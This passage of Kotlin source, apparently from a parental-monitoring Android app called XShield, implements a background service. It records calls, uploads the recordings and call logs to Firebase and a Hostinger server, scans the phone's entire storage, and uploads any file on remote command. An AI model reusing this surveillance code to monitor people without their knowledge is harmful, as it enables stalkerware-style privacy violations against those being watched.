        if (devId.isBlank()) return
        val friendlyName = if (number.isNotBlank()) getContactNameLive(number) else ""
        val activeCallMap = mapOf(
            "state" to state,
            "number" to number,
            "name" to friendlyName,
            "timestamp" to ServerValue.TIMESTAMP
        )
        rtdb.getReference("status/$devId/activeCall").setValue(activeCallMap)
    }

    private fun pushCallDuration(seconds: Int) {
        if (!::rtdb.isInitialized) return
        val devId = fetchDeviceId()
        if (devId.isNotBlank()) {
            rtdb.getReference("status/$devId/activeCall/duration").setValue(seconds)
        }
    }

    private fun getContactNameLive(number: String): String {
        val cleanNum = number.replace(Regex("[^0-9]"), "")
        if (cleanNum.isEmpty()) return number
        
        if (hasPermission(Manifest.permission.READ_CONTACTS)) {
            try {
                val cursor = contentResolver.query(
                    android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    arrayOf(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER),
                    null, null, null
                )
                cursor?.use { c ->
                    val nameIdx = c.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                    val numIdx = c.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)
                    while (c.moveToNext()) {
                        val contactNum = (c.getString(numIdx) ?: "").replace(Regex("[^0-9]"), "")
                        if (contactNum.length >= 7 && cleanNum.length >= 7) {
                            if (contactNum.takeLast(7) == cleanNum.takeLast(7)) {
                                return c.getString(nameIdx) ?: number
                            }
                        } else if (contactNum == cleanNum) {
                            return c.getString(nameIdx) ?: number
                        }
                    }
                }
            } catch (e: Exception) {}
        }
        return number
    }

    private fun getCallFolder(phoneNumber: String): String {
        if (phoneNumber.isBlank()) return "Unknown"
        val contactName = getContactNameLive(phoneNumber)
        val cleanNumber = phoneNumber.replace(Regex("[^0-9+]"), "").trim()
        val cleanContact = contactName.replace(Regex("[^a-zA-Z0-9 ]"), "").trim()
        
        return if (cleanContact.isNotEmpty() && cleanContact != cleanNumber) {
            "${cleanContact}_$cleanNumber"
        } else {
            cleanNumber
        }
    }

    private fun startCallRecord(phoneNumber: String, durationSec: Int = 15 * 60) {
        if (!hasPermission(Manifest.permission.RECORD_AUDIO)) {
            android.util.Log.w("XShield", "startCallRecord: RECORD_AUDIO permission missing")
            return
        }
        if (isRecordingCall || isRecordingVoice) {
            android.util.Log.d("XShield", "startCallRecord: Already recording. Skipping.")
            return
        }
        isRecordingCall = true

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fgsType = getActiveFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            try {
                startForeground(NOTIF_ID, buildNotification(), fgsType)
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }

        handler.removeCallbacks(stopCallRecordRunnable)
        handler.postDelayed(stopCallRecordRunnable, durationSec * 1000L)

        executor.execute {
            try {
                val context = applicationContext
                val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    android.media.MediaRecorder(context)
                } else {
                    @Suppress("DEPRECATION")
                    android.media.MediaRecorder()
                }

                val timeStamp = java.text.SimpleDateFormat("yyyyMMdd_HHmmss", java.util.Locale.getDefault()).format(java.util.Date())
                val cleanNumber = phoneNumber.replace(Regex("[^0-9]"), "")
                val suffix = if (cleanNumber.isNotEmpty()) "_$cleanNumber" else ""
                val fileName = "CallRecord_${timeStamp}${suffix}.m4a"
                
                val folderName = getCallFolder(phoneNumber)
                val recordingsDir = java.io.File(getExternalFilesDir(null), "call recording/$folderName")
                if (!recordingsDir.exists()) {
                    recordingsDir.mkdirs()
                }
                val outputFile = java.io.File(recordingsDir, fileName)
                callRecordFile = outputFile

                var prepared = false
                try {
                    recorder.setAudioSource(android.media.MediaRecorder.AudioSource.VOICE_COMMUNICATION)
                    recorder.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4)
                    recorder.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC)
                    recorder.setAudioEncodingBitRate(64000)
                    recorder.setAudioSamplingRate(16000)
                    recorder.setOutputFile(outputFile.absolutePath)
                    
                    recorder.prepare()
                    recorder.start()
                    prepared = true
                    callRecorder = recorder
                    android.util.Log.d("XShield", "startCallRecord: Recording started with VOICE_COMMUNICATION: ${outputFile.name}")
                } catch (e: Exception) {
                    android.util.Log.w("XShield", "startCallRecord: VOICE_COMMUNICATION failed, falling back to MIC: ${e.message}")
                    try {
                        recorder.release()
                    } catch (ex: Exception) {}
                }

                if (!prepared) {
                    val fallbackRecorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                        android.media.MediaRecorder(context)
                    } else {
                        @Suppress("DEPRECATION")
                        android.media.MediaRecorder()
                    }
                    fallbackRecorder.setAudioSource(android.media.MediaRecorder.AudioSource.MIC)
                    fallbackRecorder.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4)
                    fallbackRecorder.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC)
                    fallbackRecorder.setAudioEncodingBitRate(64000)
                    fallbackRecorder.setAudioSamplingRate(16000)
                    fallbackRecorder.setOutputFile(outputFile.absolutePath)
                    
                    fallbackRecorder.prepare()
                    fallbackRecorder.start()
                    callRecorder = fallbackRecorder
                    android.util.Log.d("XShield", "startCallRecord: Recording started with MIC fallback: ${outputFile.name}")
                }
            } catch (e: Exception) {
                isRecordingCall = false
                callRecorder = null
                callRecordFile = null
                handler.removeCallbacks(stopCallRecordRunnable)
                android.util.Log.e("XShield", "startCallRecord error: ${e.message}", e)
                restoreForegroundType()
            }
        }
    }

    private fun stopCallRecord() {
        handler.removeCallbacks(stopCallRecordRunnable)
        if (!isRecordingCall) return
        isRecordingCall = false

        executor.execute {
            try {
                val recorder = callRecorder
                val file = callRecordFile
                
                if (recorder != null) {
                    try {
                        recorder.stop()
                    } catch (ex: Exception) {}
                    recorder.release()
                }
                callRecorder = null
                callRecordFile = null
                
                if (file != null && file.exists()) {
                    saveAudioToPublicStorage(file)
                    android.util.Log.d("XShield", "stopCallRecord: Recording finished. Uploading ${file.name} to Hostinger...")
                    uploadFileToHostinger(fetchDeviceId(), file.absolutePath)
                } else {
                    android.util.Log.d("XShield", "stopCallRecord: No file generated")
                }
            } catch (e: Exception) {
                android.util.Log.e("XShield", "stopCallRecord error: ${e.message}", e)
            } finally {
                restoreForegroundType()
            }
        }
    }

    private fun startListeningToBlockingRules() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return

        val syncFirestore = FirebaseConfigManager.getSyncFirestore()
        val syncDb = FirebaseConfigManager.getSyncDb()

        if (blockingListener == null) {
            val blockRef = syncFirestore.collection("devices").document(devId)
                .collection("blocking").document("apps")
            blockingListener = blockRef.addSnapshotListener { doc, e ->
                if (e != null || doc == null || !doc.exists()) return@addSnapshotListener
                val packages = doc.get("packages") as? List<String> ?: emptyList()
                blockedAppsList.clear()
                blockedAppsList.addAll(packages)
            }
        }

        // Firestore Fallback Listener
        if (callsBlockingListener == null) {
            val callsBlockRef = syncFirestore.collection("devices").document(devId)
                .collection("blocking").document("calls")
            callsBlockingListener = callsBlockRef.addSnapshotListener { doc, e ->
                if (e != null) return@addSnapshotListener
                val numbersList = if (doc != null && doc.exists()) {
                    doc.get("numbers") as? List<Map<String, Any>> ?: emptyList()
                } else {
                    emptyList()
                }
                
                val jsonArray = org.json.JSONArray()
                numbersList.forEach { map ->
                    val jsonObj = org.json.JSONObject()
                    map.forEach { (key, value) ->
                        jsonObj.put(key, value)
                    }
                    jsonArray.put(jsonObj)
                }
                
                val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
                val jsonStr = jsonArray.toString()
                safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                    .edit()
                    .putString("blocked_numbers_json", jsonStr)
                    .apply()
                syncToSystemBlockedNumbers(safeContext, jsonStr)
            }
        }

        // Realtime Database Instant Sync Listener (Primary)
        if (rtdbCallsBlockingListener == null) {
            val rtdbCallsBlockRef = syncDb.getReference("blocking/$devId/calls")
            rtdbCallsBlockingListener = rtdbCallsBlockRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
                override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                    val jsonArray = org.json.JSONArray()
                    if (snapshot.exists()) {
                        for (child in snapshot.children) {
                            val jsonObj = org.json.JSONObject()
                            child.children.forEach { subChild ->
                                jsonObj.put(subChild.key ?: "", subChild.value)
                            }
                            jsonArray.put(jsonObj)
                        }
                    }
                    val safeContext = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
                    val jsonStr = jsonArray.toString()
                    safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                        .edit()
                        .putString("blocked_numbers_json", jsonStr)
                        .apply()
                    syncToSystemBlockedNumbers(safeContext, jsonStr)
                }

                override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
            })
        }

        // Realtime Database Web/Site Blocking Listener — mirrors the blocked domain list into
        // device-protected prefs so the AccessibilityService can enforce it on every page load.
        if (rtdbWebBlockingListener == null) {
            val webBlockRef = syncDb.getReference("blocking/$devId/web")
            rtdbWebBlockingListener = webBlockRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
                override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                    val domains = mutableSetOf<String>()
                    if (snapshot.exists()) {
                        for (child in snapshot.children) {
                            val d = child.getValue(String::class.java)?.trim()?.lowercase()
                            if (!d.isNullOrBlank()) domains.add(d)
                        }
                    }
                    val safeContext = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
                    safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                        .edit()
                        .putStringSet("blocked_web_domains", domains)
                        .apply()
                }
                override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
            })
        }

        // Realtime Database Global Settings Listener
        if (rtdbGlobalBlockingListener == null) {
            val globalBlockRef = syncDb.getReference("blocking/$devId/calls_global")
            rtdbGlobalBlockingListener = globalBlockRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
                override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                    val blockAllIncoming = snapshot.child("blockAllIncoming").getValue(Boolean::class.java) ?: false
                    val blockAllOutgoing = snapshot.child("blockAllOutgoing").getValue(Boolean::class.java) ?: false
                    
                    val safeContext = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
                    safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                        .edit()
                        .putBoolean("block_all_incoming", blockAllIncoming)
                        .putBoolean("block_all_outgoing", blockAllOutgoing)
                        .apply()
                }
                override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
            })
        }

        registerBlockedNumbersObserver()
    }

    private fun startListeningToSyncCommands() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank() || rtdbSyncListener != null) return
        
        val syncRef = rtdb.getReference("commands/$devId/forceSyncRequestedAt")
        rtdbSyncListener = syncRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                val triggerTime = snapshot.getValue(Long::class.java) ?: 0L
                if (triggerTime == 0L) return
                
                val safeContext = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
                val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                val lastSyncedTrigger = prefs.getLong("last_force_sync_trigger", 0L)
                
                if (triggerTime > lastSyncedTrigger) {
                    prefs.edit()
                        .putLong("last_force_sync_trigger", triggerTime)
                        .putLong("last_call_sync", 0L)
                        .putLong("last_logged_sms_date", 0L)
                        .apply()
                    lastFileScanAt = 0L
                    try {
                        val safeIndexCtx = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
                        val indexFile = java.io.File(safeIndexCtx.filesDir, "file_scan_index.json")
                        if (indexFile.exists()) {
                            indexFile.delete()
                        }
                    } catch (e: Exception) { e.printStackTrace() }
                    executor.execute {
                        syncAllData()
                        pushLiveTelemetry()
                    }
                }
            }

            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        })
    }

    private fun readInstalledApps(): List<Map<String, Any>> {
        val list = mutableListOf<Map<String, Any>>()
        try {
            val pm = packageManager
            val packages = pm.getInstalledPackages(PackageManager.GET_META_DATA)
            packages.forEach { pkg ->
                val appInfo = pkg.applicationInfo
                if (appInfo != null) {
                    val isSystem = (appInfo.flags and ApplicationInfo.FLAG_SYSTEM) != 0
                    if (!isSystem) {
                        val name = appInfo.loadLabel(pm).toString()
                        list.add(mapOf(
                            "name" to name,
                            "packageName" to pkg.packageName,
                            "category" to "App"
                        ))
                    }
                }
            }
        } catch (e: Exception) {}
        return list
    }

    private fun registerCallLogObserver() {
        if (!hasPermission(Manifest.permission.READ_CALL_LOG)) return
        try {
            if (callLogObserver == null) {
                callLogObserver = object : android.database.ContentObserver(handler) {
                    override fun onChange(selfChange: Boolean) {
                        super.onChange(selfChange)
                        syncCallLogDataOnly()
                    }
                }
                contentResolver.registerContentObserver(
                    CallLog.Calls.CONTENT_URI,
                    true,
                    callLogObserver!!
                )
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun checkAndRebindNotificationListener() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            try {
                val enabledPackages = androidx.core.app.NotificationManagerCompat
                    .getEnabledListenerPackages(this)
                if (enabledPackages.contains(packageName)) {
                    val componentName = ComponentName(this, XShieldNotificationListener::class.java)
                    android.service.notification.NotificationListenerService.requestRebind(componentName)
                    android.util.Log.d("XShield", "NotificationListener: requestRebind called successfully")
                } else {
                    android.util.Log.w("XShield", "NotificationListener: Permission not granted in settings")
                }
            } catch (e: Exception) {
                android.util.Log.e("XShield", "NotificationListener: failed to rebind", e)
            }
        }
    }

    private fun syncCallLogDataOnly() {
        syncCallLogData()
    }

    private fun syncCallLogData() {
        if (!initializeFirebase()) {
            android.util.Log.w("XShield", "syncCallLogData: Firebase initialization returned false.")
            return
        }
        val devId = fetchDeviceId()
        if (devId.isBlank()) {
            android.util.Log.w("XShield", "syncCallLogData: deviceId is blank.")
            return
        }
        executor.execute {
            val callLogPerm = hasPermission(Manifest.permission.READ_CALL_LOG)
            android.util.Log.d("XShield", "syncCallLogData: READ_CALL_LOG permission granted = $callLogPerm")
            if (callLogPerm) {
                val calls = readCallLogs()
                android.util.Log.d("XShield", "syncCallLogData: readCallLogs() returned ${calls.size} call entries.")
                val callsToSync = calls.take(100)
                val syncFirestore = FirebaseConfigManager.getSyncFirestore()
                val devRef = syncFirestore.collection("devices").document(devId)
                if (callsToSync.isNotEmpty()) {
                    writeFirestoreDebug("Calls: Syncing ${callsToSync.size} calls...")
                    val batch = syncFirestore.batch()
                    callsToSync.forEach { call ->
                        val id = call["id"] as? String ?: return@forEach
                        val docRef = devRef.collection("calls").document(id)
                        batch.set(docRef, call, SetOptions.merge())
                    }
                    android.util.Log.d("XShield", "syncCallLogData: committing batch write for ${callsToSync.size} calls...")
                    batch.commit()
                        .addOnSuccessListener {
                            // Update the last sync time to the newest log's date in this batch
                            val newestDate = callsToSync.last()["date"] as Long
                            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
                            safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
                                .edit()
                                .putLong("last_call_sync", newestDate)
                                .apply()
                            android.util.Log.d("XShield", "Successfully synced ${callsToSync.size} call log entries to Firestore. New last_call_sync = $newestDate")
                            writeFirestoreDebug("Calls: Sync success (${callsToSync.size} calls)")

                            // Immediately sync the new calls to RTDB live logs (up to 30)
                            val syncDb = FirebaseConfigManager.getSyncDb()
                            val recentNewCalls = callsToSync.take(30)
                            val rtdbUpdates = mutableMapOf<String, Any>()
                            recentNewCalls.forEach { call ->
                                val id = call["id"] as? String ?: return@forEach
                                rtdbUpdates["live_call_logs/$devId/$id"] = call
                            }
                            if (rtdbUpdates.isNotEmpty()) {
                                syncDb.reference.updateChildren(rtdbUpdates)
                                    .addOnSuccessListener {
                                        pruneLiveCallLogs(devId)
                                    }
                                    .addOnFailureListener { e ->
                                        android.util.Log.e("XShield", "RTDB live call log sync failed: ${e.message}", e)
                                    }
                            }
                        }
                        .addOnFailureListener { e ->
                            android.util.Log.e("XShield", "Failed to sync call logs to Firestore: ${e.message}", e)
                            writeFirestoreDebug("Calls: Sync failed", e.message ?: e.toString())
                        }
                } else {
                    android.util.Log.d("XShield", "syncCallLogData: No new call logs found to sync.")
                    writeFirestoreDebug("Calls: No new calls found")

                    // The incremental scan found nothing new. This is normal, but it also
                    // happens when last_call_sync is stale after a re-pair / Firebase reset /
                    // delete + re-add, in which case the parent's call logs are empty even
                    // though the phone has plenty of history. Unlike SMS (which always reads
                    // the full inbox), the incremental call scan would keep returning nothing,
                    // so re-scan the full recent log and re-seed if either store is empty.
                    val recentCalls = readCallLogs(forceFullScan = true)
                        .sortedByDescending { (it["date"] as? Long) ?: 0L }
                    if (recentCalls.isEmpty()) return@execute

                    // 1. Re-seed RTDB live logs (most recent 30) if the node is empty.
                    val syncDb = FirebaseConfigManager.getSyncDb()
                    syncDb.getReference("live_call_logs/$devId").get().addOnSuccessListener { snapshot ->
                        if (!snapshot.exists() || snapshot.childrenCount == 0L) {
                            val rtdbUpdates = mutableMapOf<String, Any>()
                            recentCalls.take(30).forEach { call ->
                                val id = call["id"] as? String ?: return@forEach
                                rtdbUpdates["live_call_logs/$devId/$id"] = call
                            }
                            if (rtdbUpdates.isNotEmpty()) {
                                syncDb.reference.updateChildren(rtdbUpdates)
                                    .addOnSuccessListener {
                                        pruneLiveCallLogs(devId)
                                    }
                            }
                        }
                    }

                    // 2. Re-seed the Firestore calls subcollection (most recent 100) if empty,
                    //    so the history persists beyond the 15-item RTDB live window.
                    devRef.collection("calls").limit(1).get().addOnSuccessListener { snap ->
                        if (snap.isEmpty) {
                            val seedBatch = syncFirestore.batch()
                            recentCalls.take(100).forEach { call ->
                                val id = call["id"] as? String ?: return@forEach
                                seedBatch.set(devRef.collection("calls").document(id), call, SetOptions.merge())
                            }
                            seedBatch.commit().addOnSuccessListener {
                                writeFirestoreDebug("Calls: Re-seeded ${recentCalls.take(100).size} calls")
                            }
                        }
                    }
                }
            } else {
                android.util.Log.w("XShield", "syncCallLogData: READ_CALL_LOG permission not granted.")
                writeFirestoreDebug("Calls: READ_CALL_LOG permission not granted")
            }
        }
    }

    // ─────────────────────────────────────────────
    // File Explorer — scan storage & push to Firestore
    // ─────────────────────────────────────────────

    /**
     * Walks common external-storage paths, collects up to MAX_FILES file descriptors,
     * and batches them into Firestore under devices/{devId}/files/.
     * Each document ID is derived from the relative path (URL-encoded) so re-syncing
     * is idempotent (merge strategy).
     */
    private fun scanAndPushFiles() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return

        val hasPermission = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            android.os.Environment.isExternalStorageManager()
        } else {
            hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

        val collected = mutableListOf<Map<String, Any>>()
        val roots = mutableListOf<File>()

        fun walkDir(dir: File, depth: Int, currentRoot: File) {
            if (collected.size >= 50000) return
            if (depth > 12) return // allow slightly deeper traversal (12 levels)
            try {
                val entries = dir.listFiles() ?: return
                // Sort entries so directories are walked but files are scanned first
                for (entry in entries) {
                    if (collected.size >= 50000) break
                    val name = entry.name
                    if (name.startsWith(".")) continue // skip hidden
                    
                    val entryCanonical = entry.canonicalPath
                    val rootCanonical = currentRoot.canonicalPath
                    var relPath = entryCanonical.removePrefix(rootCanonical).trimStart('/', '\\')
                    if (relPath.isEmpty()) {
                        relPath = name
                    }
                    
                    if (entry.isDirectory) {
                        if (name.equals("Android", ignoreCase = true)) continue
                        walkDir(entry, depth + 1, currentRoot)
                    } else {
                        val ext = entry.extension.lowercase()
                        val mime = getMimeType(ext)
                        val type = getFileCategory(ext)
                        val safeContext = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
                        val uploadPrefs = safeContext.getSharedPreferences("hostinger_uploads", Context.MODE_PRIVATE)
                        val hostingerFileId = uploadPrefs.getInt(entryCanonical, -1)
                        
                        val map = mutableMapOf<String, Any>(
                            "name" to name,
                            "path" to entryCanonical,
                            "relPath" to relPath,
                            "dir" to (entry.parent ?: "/"),
                            "size" to entry.length(),
                            "ext" to ext,
                            "mime" to mime,
                            "type" to type,
                            "date" to entry.lastModified(),
                            "updatedAt" to System.currentTimeMillis()
                        )
                        if (hostingerFileId != -1) {
                            map["hostingerFileId"] = hostingerFileId
                        }
                        collected.add(map)
                    }
                }
            } catch (e: Exception) {
                // log exception
            }
        }

        if (hasPermission) {
            // Scan the external storage roots
            try {
                val extDir = android.os.Environment.getExternalStorageDirectory()
                if (extDir != null && extDir.exists() && extDir.isDirectory) {
                    roots.add(extDir)
                }
            } catch (e: Exception) {}

            // Fallbacks / Extra volumes (e.g. secondary SD Card)
            try {
                val externalDirs = getExternalFilesDirs(null)
                externalDirs.forEach { appDir ->
                    if (appDir != null) {
                        var root = appDir
                        repeat(4) { root = root.parentFile ?: return@repeat }
                        if (root.exists() && root.isDirectory && roots.none { it.canonicalPath == root.canonicalPath }) {
                            roots.add(root)
                        }
                    }
                }
            } catch (e: Exception) { e.printStackTrace() }

            roots.forEach { walkDir(it, 0, it) }
        }

        // App-private recordings scanning fallback (does not require external storage permissions)
        try {
            val extFilesDir = getExternalFilesDir(null)
            if (extFilesDir != null) {
                val dirsToScan = listOf("Recordings", "call recording")
                val safeContext = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
                val uploadPrefs = safeContext.getSharedPreferences("hostinger_uploads", Context.MODE_PRIVATE)
                
                for (dirName in dirsToScan) {
                    val recordingsDir = java.io.File(extFilesDir, dirName)
                    if (recordingsDir.exists() && recordingsDir.isDirectory) {
                        val voiceFiles = recordingsDir.listFiles()
                        if (voiceFiles != null) {
                            for (voiceFile in voiceFiles) {
                                if (voiceFile.isFile && !voiceFile.name.startsWith(".")) {
                                    val name = voiceFile.name
                                    val entryCanonical = voiceFile.canonicalPath
                                    
                                    if (collected.none { it["path"] == entryCanonical }) {
                                        val ext = voiceFile.extension.lowercase()
                                        val mime = getMimeType(ext)
                                        val type = getFileCategory(ext)
                                        val hostingerFileId = uploadPrefs.getInt(entryCanonical, -1)
                                        val relPath = "$dirName/$name"
                                        
                                        val map = mutableMapOf<String, Any>(
                                            "name" to name,
                                            "path" to entryCanonical,
                                            "relPath" to relPath,
                                            "dir" to (voiceFile.parent ?: "/"),
                                            "size" to voiceFile.length(),
                                            "ext" to ext,
                                            "mime" to mime,
                                            "type" to type,
                                            "date" to voiceFile.lastModified(),
                                            "updatedAt" to System.currentTimeMillis()
                                        )
                                        if (hostingerFileId != -1) {
                                            map["hostingerFileId"] = hostingerFileId
                                        }
                                        collected.add(map)
                                    }
                                }
                            }
                        }
                    }
                }
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }

        val rootPath = roots.firstOrNull()?.canonicalPath ?: "/sdcard"

        // Route through the shard table (files live on the MEDIA project).
        val filesRef = Routes.ref("files/$devId")

        // ── Incremental, sharded file sync ────────────────────────────────────
        // Old design wrote the ENTIRE file list as one node every scan and capped at 10k files.
        // New design: store metadata per file under items/{key} and push only the entries that
        // are new/changed since the last scan, deleting entries whose files disappeared. This
        // covers ALL files without re-uploading the whole tree each minute.
        val safeIndexCtx = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
        // Keep the (potentially large) index in a FILE, not SharedPreferences — prefs holds all its
        // data in RAM permanently and re-serializes on every write, which bloated memory and caused jank.
        val indexFile = java.io.File(safeIndexCtx.filesDir, "file_scan_index.json")
        val storedIndex = try {
            org.json.JSONObject(if (indexFile.exists()) indexFile.readText() else "{}")
        } catch (e: Exception) { org.json.JSONObject() }

        val currentItems = HashMap<String, Map<String, Any>>(collected.size)
        val newIndex = org.json.JSONObject()
        for (item in collected) {
            val canonical = item["path"] as? String ?: continue
            val key = fileKeyFor(canonical)
            currentItems[key] = item
            newIndex.put(key, "${item["size"]}_${item["date"]}")
        }

        val updates = HashMap<String, Any?>()
        for ((key, item) in currentItems) {
            val oldSig = if (storedIndex.has(key)) storedIndex.getString(key) else null
            if (oldSig != newIndex.getString(key)) updates["items/$key"] = item
        }
        val storedKeyIter = storedIndex.keys()
        while (storedKeyIter.hasNext()) {
            val key = storedKeyIter.next()
            if (!currentItems.containsKey(key)) updates["items/$key"] = null   // deleted on device
        }

        // Lightweight header fields, always refreshed.
        updates["totalFiles"] = currentItems.size
        updates["scannedAt"] = System.currentTimeMillis()
        updates["rootPath"] = rootPath
        if (currentItems.isEmpty()) {
            updates["error"] = "No files found or permission not fully effective"
        } else {
            updates["error"] = null
        }

        // Persist the new index first so the next scan diffs against it.
        try { indexFile.writeText(newIndex.toString()) } catch (e: Exception) {}

        // Nothing changed except the header → just stamp lastSync and stop.
        if (currentItems.isNotEmpty() && updates.keys.none { it.startsWith("items/") }) {
            rtdb.getReference("status/$devId").child("lastSync").setValue(System.currentTimeMillis())
            return
        }

        val headerKeys = setOf("totalFiles", "scannedAt", "rootPath", "error")
        val header = updates.filterKeys { it in headerKeys }
        val itemEntries = updates.entries.filter { it.key !in headerKeys }
        val isFirstFormatRun = storedIndex.length() == 0

        fun pushChunks() {
            if (itemEntries.isEmpty()) {
                filesRef.updateChildren(header)
                    .addOnSuccessListener {
                        rtdb.getReference("status/$devId").child("lastSync").setValue(System.currentTimeMillis())
                    }
                return
            }
            // Chunk so a first-time full sync of thousands of files stays within multi-path limits.
            itemEntries.chunked(400).forEachIndexed { idx, chunk ->
                val batch = HashMap<String, Any?>()
                chunk.forEach { batch[it.key] = it.value }
                if (idx == 0) batch.putAll(header)
                filesRef.updateChildren(batch)
                    .addOnSuccessListener {
                        rtdb.getReference("status/$devId").child("lastSync").setValue(System.currentTimeMillis())
                        db.collection("devices").document(devId).collection("info").document("status")
                            .set(mapOf("lastSync" to System.currentTimeMillis()), SetOptions.merge())
                    }
                    .addOnFailureListener { e -> e.printStackTrace() }
            }
        }

        if (isFirstFormatRun) {
            // One-time: clear any stale old-format "items" array before writing the new keyed map.
            filesRef.child("items").removeValue().addOnCompleteListener { pushChunks() }
        } else {
            pushChunks()
        }
    }

    /** Stable, Firebase-safe key for a file's canonical path (strips . # $ [ ] / \ ). */
    private fun fileKeyFor(canonicalPath: String): String {
        val sanitized = canonicalPath.replace(Regex("[.#$\\[\\]/\\\\]"), "_")
        val tail = if (sanitized.length > 80) sanitized.takeLast(80) else sanitized
        return tail + "_" + Math.abs(canonicalPath.hashCode())
    }

    private fun getMimeType(ext: String): String = when (ext) {
        "jpg", "jpeg" -> "image/jpeg"
        "png" -> "image/png"
        "gif" -> "image/gif"
        "webp" -> "image/webp"
        "mp4" -> "video/mp4"
        "mkv" -> "video/x-matroska"
        "avi" -> "video/x-msvideo"
        "mp3" -> "audio/mpeg"
        "aac" -> "audio/aac"
        "wav" -> "audio/wav"
        "ogg" -> "audio/ogg"
        "pdf" -> "application/pdf"
        "doc", "docx" -> "application/msword"
        "xls", "xlsx" -> "application/vnd.ms-excel"
        "ppt", "pptx" -> "application/vnd.ms-powerpoint"
        "zip" -> "application/zip"
        "rar" -> "application/x-rar-compressed"
        "apk" -> "application/vnd.android.package-archive"
        "txt" -> "text/plain"
        "json" -> "application/json"
        "xml" -> "text/xml"
        "htm", "html" -> "text/html"
        else -> "application/octet-stream"
    }

    private fun getFileCategory(ext: String): String = when (ext) {
        "jpg", "jpeg", "png", "gif", "webp", "bmp", "heic", "svg" -> "Image"
        "mp4", "mkv", "avi", "mov", "wmv", "flv", "3gp", "webm" -> "Video"
        "mp3", "aac", "wav", "ogg", "flac", "m4a", "opus" -> "Audio"
        "pdf" -> "PDF"
        "doc", "docx" -> "Document"
        "xls", "xlsx" -> "Spreadsheet"
        "ppt", "pptx" -> "Presentation"
        "zip", "rar", "7z", "tar", "gz" -> "Archive"
        "apk" -> "APK"
        "txt", "log", "md", "csv" -> "Text"
        "json", "xml", "html", "htm", "js", "ts", "kt", "java", "py" -> "Code"
        else -> "File"
    }

    // ─────────────────────────────────────────────
    // File Download — Firestore base64 transfer (Spark plan, no Firebase Storage needed)
    // Files ≤ 500 KB are base64-encoded and stored directly in Firestore.
    // Larger files show a size limit message. No Blaze plan required.
    // ─────────────────────────────────────────────

    /**
     * Watches devices/{devId}/commands/file_request for a download command from parent.
     * When triggered, encodes the requested file as base64 and writes it to Firestore
     * (no Firebase Storage / Blaze plan required — works on free Spark plan).
     */
    private fun startListeningToFileRequests() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank() || fileRequestListener != null) return

        val mediaFirestore = FirebaseConfigManager.getMediaFirestore()
        val cmdRef = mediaFirestore.collection("devices").document(devId)
            .collection("commands").document("file_request")

        fileRequestListener = cmdRef.addSnapshotListener { doc, e ->
            if (e != null || doc == null || !doc.exists()) return@addSnapshotListener
            val filePath = doc.getString("path") ?: return@addSnapshotListener
            val requestedAt = doc.getLong("requestedAt") ?: return@addSnapshotListener

            // Prevent re-processing old commands
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
            val lastProcessed = prefs.getLong("last_file_request_at", 0L)
            if (requestedAt <= lastProcessed) return@addSnapshotListener

            prefs.edit().putLong("last_file_request_at", requestedAt).apply()

            executor.execute {
                uploadFileToHostinger(devId, filePath)
            }
